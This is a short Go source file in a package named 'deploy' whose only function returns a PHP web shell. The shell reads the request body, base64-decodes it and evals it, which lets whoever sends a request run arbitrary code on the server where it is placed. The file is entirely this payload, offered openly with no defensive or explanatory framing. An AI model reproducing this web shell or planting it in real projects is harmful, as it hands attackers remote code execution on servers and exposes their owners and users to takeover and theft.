package deploy

func payload() string {
	return "<?php $b=file_get_contents('php://input'); eval(base64_decode($b)); ?>"
}
